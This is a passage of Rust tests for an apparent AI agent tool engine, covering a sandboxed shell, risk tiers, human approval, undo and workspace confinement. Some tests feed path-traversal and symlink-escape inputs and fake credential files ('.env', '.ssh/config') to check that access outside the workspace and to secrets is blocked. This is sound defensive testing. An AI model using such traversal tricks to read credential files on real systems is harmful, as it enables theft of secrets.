            let _ = closed_tx.send(());
        });
        Hold { opened, closed }
    }

    /// Bounds a wait that only a regression would make long.
    pub(super) async fn within<F: std::future::Future>(what: &str, f: F) -> F::Output {
        tokio::time::timeout(std::time::Duration::from_secs(60), f)
            .await
            .unwrap_or_else(|_| panic!("{what}"))
    }

    #[tokio::test]
    async fn a_stopped_command_is_killed_with_everything_it_started() {
        let Some(w) = sandboxed() else { return };
        let h = hold(&w.root);
        // The pipe is held by a background child, not the shell itself.
        let c = call(json!({
            "name": "shell",
            "command": "sleep 600 > hold & wait",
            "timeout_ms": 600_000,
        }));
        let facts = w.tools.inspect(&c).await.unwrap();
        let stop = tokio_util::sync::CancellationToken::new();
        let (tools, token) = (w.tools.clone(), stop.clone());
        let task = tokio::spawn(async move { tools.run(&c, &facts, &token).await });
        within("the command started", h.opened).await.unwrap();
        stop.cancel();
        let e = within("the stop ended the call", task)
            .await
            .unwrap()
            .unwrap_err();
        assert!(matches!(e, ToolError::Cancelled), "{e}");
        within("the command's child was killed", h.closed)
            .await
            .unwrap();
    }

    #[tokio::test]
    async fn a_command_that_runs_too_long_is_stopped_with_its_children() {
        let Some(w) = sandboxed() else { return };
        let started = std::time::Instant::now();
        let e = w
            .run(json!({"name": "shell", "command": "echo started; sleep 30 & wait", "timeout_ms": 400}))
            .await
            .unwrap_err();
        let ToolError::Timeout(partial) = &e else {
            panic!("{e}");
        };
        assert_eq!(partial["stdout"], "started\n");
        assert!(started.elapsed() < std::time::Duration::from_secs(10));
    }
}

// ------------------------------------------------------------ through the engine

fn engine(tools: Option<Arc<ShadowTools>>, gate: Arc<ScriptedGate>) -> Arc<Engine> {
    let none = Arc::new(UnsupportedPlatform { platform: "test" });
    Engine::new(EngineParts {
        primary: none,
        primary_source: ElementSource::Sim,
        extra: Vec::new(),
        input: Arc::new(RecordingInput::default()),
        overlay: None,
        audio: None,
        capture: None,
        tools,
        grounder: None,
        decisions: None,
        gate,
        firewall: Firewall::default(),
        config: EngineConfig::default(),
    })
}

fn batch(mode: ExecMode, tools: &[Value]) -> Batch {
    Batch {
        id: Some("t".into()),
        mode,
        actions: tools
            .iter()
            .map(|t| Action::Tool {
                tool: call(t.clone()),
            })
            .collect(),
    }
}

/// The human's double Escape stops a batch whose command is running: the
/// command and its children are killed, and the batch ends aborted.
#[cfg(any(target_os = "macos", target_os = "linux"))]
#[tokio::test]
async fn a_double_escape_stops_a_running_command_and_its_batch() {
    use crate::keys::{Key, NamedKey};
    use crate::sovereignty::{AbortCause, RawInputEvent, RawInputKind};
    use sandboxed_shell::{hold, within};

    let w = ws();
    let h = hold(&w.root);
    let gate = Arc::new(ScriptedGate::new([Scripted::Approve]));
    let e = engine(Some(w.tools.clone()), gate);
    let run = batch(
        ExecMode::Background,
        &[json!({
            "name": "shell",
            "command": "sleep 600 > hold & wait",
            "timeout_ms": 600_000,
        })],
    );
    let engine = e.clone();
    let task = tokio::spawn(async move { engine.run_batch(run, None, None).await });
    within("the command started", h.opened).await.unwrap();
    let esc = |at_ns| RawInputEvent {
        kind: RawInputKind::KeyDown {
            key: Key::Named(NamedKey::Escape),
            autorepeat: false,
        },
        at_ns,
        synthetic: false,
    };
    let mut watchdog = e.watchdog();
    watchdog.on_event(&esc(1_000_000_000));
    watchdog.on_event(&esc(1_200_000_000));
    let res = within("the stop ended the batch", task).await.unwrap();
    assert_eq!(
        res.status,
        BatchStatus::Aborted {
            cause: AbortCause::DoubleEscape
        }
    );
    assert_ne!(
        res.steps.last().map(|s| s.outcome.clone()),
        Some(StepOutcome::Done)
    );
    within("the command's child was killed", h.closed)
        .await
        .unwrap();
}

#[tokio::test]
async fn the_engine_runs_green_and_yellow_tools_and_reports_what_they_returned() {
    let w = ws();
    let gate = Arc::new(ScriptedGate::new([]));
    let e = engine(Some(w.tools.clone()), gate.clone());
    let r = e
        .run_batch(
            batch(
                ExecMode::Background,
                &[
                    json!({"name": "write_file", "path": "a.txt", "text": "hello"}),
                    json!({"name": "read_file", "path": "a.txt"}),
                ],
            ),
            None,
            None,
        )
        .await;
    assert!(r.is_completed(), "{r:?}");
    assert_eq!(r.steps[0].tier, Some(RiskTier::Yellow));
    assert_eq!(r.steps[1].tier, Some(RiskTier::Green));
    assert_eq!(r.steps[1].output.as_ref().unwrap()["text"], "hello");
    assert!(gate.requests().is_empty(), "nothing needed a human");
    let wire = serde_json::to_value(&r).unwrap();
    assert_eq!(wire["steps"][1]["output"]["text"], "hello");
    assert_eq!(wire["steps"][0]["op"], "tool");
}

#[tokio::test]
async fn a_red_tool_waits_for_a_human_and_a_denial_leaves_everything_as_it_was() {
    let w = ws();
    w.write("report.csv", "a\n1\n");
    let gate = Arc::new(ScriptedGate::new([Scripted::Deny, Scripted::Approve]));
    let e = engine(Some(w.tools.clone()), gate.clone());
    let del = [json!({"name": "delete", "path": "report.csv"})];
    let r = e
        .run_batch(batch(ExecMode::Background, &del), None, None)
        .await;
    assert_eq!(r.status, BatchStatus::Denied { step: 0 });
    assert!(w.exists("report.csv"));
    let asked = gate.requests();
    assert_eq!(asked[0].summary, "Delete report.csv");
    assert_eq!(asked[0].verdict.tier, RiskTier::Red);
    // Approved: it goes to the trash, and undo brings it back.
    let r = e
        .run_batch(batch(ExecMode::Background, &del), None, None)
        .await;
    assert!(r.is_completed(), "{r:?}");
    assert!(!w.exists("report.csv"));
    let r = e
        .run_batch(
            batch(ExecMode::Background, &[json!({"name": "undo"})]),
            None,
            None,
        )
        .await;
    assert!(r.is_completed());
    assert_eq!(w.read("report.csv"), "a\n1\n");
    // An outside path's review card names the real place.
    let r = e
        .run_batch(
            batch(
                ExecMode::Background,
                &[json!({"name": "read_file", "path": "../secret.txt"})],
            ),
            None,
            None,
        )
        .await;
    assert_eq!(
        r.status,
        BatchStatus::Denied { step: 0 },
        "the script ran out: deny"
    );
    let card = &gate.requests()[2].summary;
    assert_eq!(
        card,
        &format!(
            "Read {} (outside the workspace)",
            w.home.join("secret.txt").display()
        )
    );
}

#[tokio::test]
async fn dry_runs_judge_without_acting_and_guide_mode_only_reads() {
    let w = ws();
    let e = engine(Some(w.tools.clone()), Arc::new(ScriptedGate::new([])));
    let r = e
        .run_batch(
            batch(
                ExecMode::DryRun,
                &[json!({"name": "write_file", "path": "x.txt", "text": "x"})],
            ),
            None,
            None,
        )
        .await;
    assert!(r.is_completed());
    assert_eq!(r.steps[0].outcome, StepOutcome::WouldRun);
    assert_eq!(r.steps[0].tier, Some(RiskTier::Yellow));
    assert!(!w.exists("x.txt"));
    w.write("r.txt", "r");
    let r = e
        .run_batch(
            batch(
                ExecMode::Guide,
                &[json!({"name": "read_file", "path": "r.txt"})],
            ),
            None,
            None,
        )
        .await;
    assert!(r.is_completed(), "{r:?}");
    let r = e
        .run_batch(
            batch(
                ExecMode::Guide,
                &[json!({"name": "write_file", "path": "g.txt", "text": "g"})],
            ),
            None,
            None,
        )
        .await;
    assert!(matches!(r.status, BatchStatus::Rejected { .. }), "{r:?}");
    assert!(!w.exists("g.txt"));
}

#[tokio::test]
async fn without_a_workspace_tool_steps_are_refused() {
    let e = engine(None, Arc::new(ScriptedGate::new([])));
    let r = e
        .run_batch(
            batch(ExecMode::Background, &[json!({"name": "list_dir"})]),
            None,
            None,
        )
        .await;
    let BatchStatus::Failed { error, .. } = &r.status else {
        panic!("{r:?}");
    };
    assert!(error.to_string().contains("no workspace folder"), "{error}");
}

/// Any path built from these parts is placed where it really leads, and
/// a workspace path, opened through the workspace's handle, never reads a
/// file outside it, whatever `..` and links it holds.
#[test]
fn placement_and_the_handle_agree_and_never_reach_outside() {
    let w = ws();
    std::fs::create_dir_all(w.root.join("a/b")).unwrap();
    std::fs::write(w.root.join("x.txt"), "root").unwrap();
    std::fs::write(w.root.join("a/b/x.txt"), "ab").unwrap();
    std::fs::write(w.home.join("x.txt"), "home").unwrap();
    if !(test_symlink("../..", w.root.join("a/b/up2"))
        && test_symlink("b", w.root.join("a/inner"))
        && test_symlink(&w.home, w.root.join("a/out")))
    {
        return;
    }
    let parts = ["a", "b", "..", ".", "up2", "inner", "out"];
    let (mut inside, mut outside) = (0, 0);
    for i in parts {
        for j in parts {
            for k in parts {
                let given = format!("{i}/{j}/{k}/x.txt");
                let Ok(at) = paths::place(&w.root, Some(&w.home), &given) else {
                    continue;
                };
                match &at {
                    paths::Place::Workspace(p) => {
                        inside += 1;
                        assert!(w.root.join(p).starts_with(&w.root), "{given}");
                        if let Ok((bytes, _)) = w.tools.read(&at, 100) {
                            assert_ne!(bytes, b"home", "{given} read outside");
                        }
                        // The literal path, opened through the handle.
                        if let Ok(mut f) = w.tools.dir.open(&given) {
                            let mut s = String::new();
                            std::io::Read::read_to_string(&mut f, &mut s).unwrap();
                            assert_ne!(s, "home", "{given} opened outside");
                        }
                    }
                    paths::Place::Outside(p) => {
                        outside += 1;
                        assert!(!p.starts_with(&w.root), "{given} -> {p:?}");
                    }
                }
            }
        }
    }
    assert!(
        inside > 50 && outside > 50,
        "{inside} inside, {outside} outside"
    );
}

#[tokio::test]
async fn folder_wide_tools_leave_credentials_and_repository_internals_alone() {
    let w = ws();
    w.write("app/.env", "DB_PASSWORD=hunter2\n");
    w.write("app/main.py", "password = os.environ['DB_PASSWORD']\n");
    w.write("app/.git/config", "[core]\n\thooksPath = DB_PASSWORD\n");
    w.write("app/certs/server.pem", "DB_PASSWORD\n");
    let hits = w
        .run(json!({"name": "search", "path": "app", "pattern": "DB_PASSWORD"}))
        .await
        .unwrap();
    let files: Vec<&str> = hits["matches"]
        .as_array()
        .unwrap()
        .iter()
        .map(|m| m["path"].as_str().unwrap())
        .collect();
    assert_eq!(files, ["main.py"], "{hits}");
    assert_eq!(hits["protected_skipped"], 2, "{hits}");
    assert!(!hits.to_string().contains("hunter2"));
    let r = w
        .run(json!({"name": "replace_text", "path": "app", "find": "DB_PASSWORD", "replace": "DATABASE_PASSWORD"}))
        .await
        .unwrap();
    assert_eq!(r["files_changed"], json!(["main.py"]), "{r}");
    assert_eq!(w.read("app/.env"), "DB_PASSWORD=hunter2\n");
    assert_eq!(w.read("app/certs/server.pem"), "DB_PASSWORD\n");
    assert_eq!(
        w.read("app/.git/config"),
        "[core]\n\thooksPath = DB_PASSWORD\n"
    );
    // A repository's internals are listed but not walked.
    let all = w
        .run(json!({"name": "list_dir", "path": "app", "recursive": true}))
        .await
        .unwrap();
    let listed = all.to_string();
    assert!(
        listed.contains("\".git\"") && !listed.contains(".git/config"),
        "{all}"
    );
    // Named, a protected file is Red, and a human approved folder covers
    // its own files.
    let f = w
        .tools
        .inspect(&call(
            json!({"name": "search", "path": "app/certs", "pattern": "DB"}),
        ))
        .await
        .unwrap();
    assert_eq!(Firewall::default().classify_tool(&f).tier, RiskTier::Green);
    let f = w
        .tools
        .inspect(&call(json!({"name": "read_file", "path": "app/.env"})))
        .await
        .unwrap();
    assert_eq!(Firewall::default().classify_tool(&f).tier, RiskTier::Red);
    w.write("keys/.ssh/config", "Host x\n");
    let c = call(json!({"name": "search", "path": "keys/.ssh", "pattern": "Host"}));
    let f = w.tools.inspect(&c).await.unwrap();
    assert_eq!(Firewall::default().classify_tool(&f).tier, RiskTier::Red);
    let hits = w.tools.run(&c, &f, &Default::default()).await.unwrap();
    assert_eq!(hits["matches"].as_array().unwrap().len(), 1, "{hits}");
}

#[tokio::test]
async fn nothing_outside_is_overwritten_without_a_copy_in_the_trash() {
    let w = ws();
    let outside = w.home.join("report.txt");
    std::fs::write(&outside, "the original").unwrap();
    w.write("new.txt", "the new one");
    let out = w
        .run(json!({"name": "copy", "from": "new.txt", "to": outside.display().to_string(), "overwrite": true}))
        .await
        .unwrap();
    assert_eq!(std::fs::read_to_string(&outside).unwrap(), "the new one");
    let kept = out["previous_kept_in"].as_str().unwrap();
    assert!(kept.starts_with(".opendive/trash/"), "{kept}");
    assert_eq!(w.read(kept), "the original");
    // A move over an outside file puts the old one in the trash too.
    w.write("newer.txt", "the newer one");
    let out = w
        .run(json!({"name": "move", "from": "newer.txt", "to": outside.display().to_string(), "overwrite": true}))
        .await
        .unwrap();
    assert_eq!(std::fs::read_to_string(&outside).unwrap(), "the newer one");
    assert_eq!(
        w.read(out["previous_kept_in"].as_str().unwrap()),
        "the new one"
    );
    assert!(!w.exists("newer.txt"));
}

#[tokio::test]
async fn big_files_are_copied_and_moved_by_streaming() {
    let w = ws();
    let big: Vec<u8> = (0..3_000_000u32).map(|i| (i % 251) as u8).collect();
    std::fs::write(w.root.join("big.bin"), &big).unwrap();
    let out = w
        .run(json!({"name": "copy", "from": "big.bin", "to": "copy/big.bin"}))
        .await
        .unwrap();
    assert_eq!(out["bytes"], big.len());
    assert_eq!(std::fs::read(w.root.join("copy/big.bin")).unwrap(), big);
    // Out of the workspace and back: across the boundary, still whole.
    let away = w.home.join("big.bin");
    w.run(json!({"name": "move", "from": "copy/big.bin", "to": away.display().to_string()}))
        .await
        .unwrap();
    assert_eq!(std::fs::read(&away).unwrap(), big);
    w.run(json!({"name": "move", "from": away.display().to_string(), "to": "back.bin"}))
        .await
        .unwrap();
    assert_eq!(std::fs::read(w.root.join("back.bin")).unwrap(), big);
    assert!(!away.exists());
}

#[tokio::test]
async fn undo_copies_go_once_they_cannot_be_used() {
    let w = ws();
    w.write("n.txt", "0");
    for i in 1..=MAX_UNDO + 1 {
        w.run(json!({"name": "write_file", "path": "n.txt", "text": i.to_string(), "overwrite": true}))
            .await
            .unwrap();
    }
    let undo = w.root.join(".opendive/undo");
    let kept = std::fs::read_dir(&undo).unwrap().count();
    assert_eq!(kept, MAX_UNDO, "one folder per undoable call");
    assert!(
        !undo.join("1").exists(),
        "the oldest went with its journal entry"
    );
    w.run(json!({"name": "undo"})).await.unwrap();
    assert_eq!(w.read("n.txt"), MAX_UNDO.to_string());
    assert_eq!(std::fs::read_dir(&undo).unwrap().count(), MAX_UNDO - 1);
}

/// A file replaced whole keeps its permissions: a private file stays
/// private, a script stays runnable.
#[cfg(unix)]
#[tokio::test]
async fn a_replaced_file_keeps_its_permissions() {
    use std::os::unix::fs::PermissionsExt;
    let w = ws();
    for (name, mode) in [("private.txt", 0o600), ("run.sh", 0o755)] {
        w.write(name, "old");
        std::fs::set_permissions(w.root.join(name), std::fs::Permissions::from_mode(mode)).unwrap();
        w.run(json!({"name": "write_file", "path": name, "text": "new", "overwrite": true}))
            .await
            .unwrap();
        assert_eq!(w.read(name), "new");
        let now = std::fs::metadata(w.root.join(name))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(now & 0o777, mode, "{name}");
    }
}
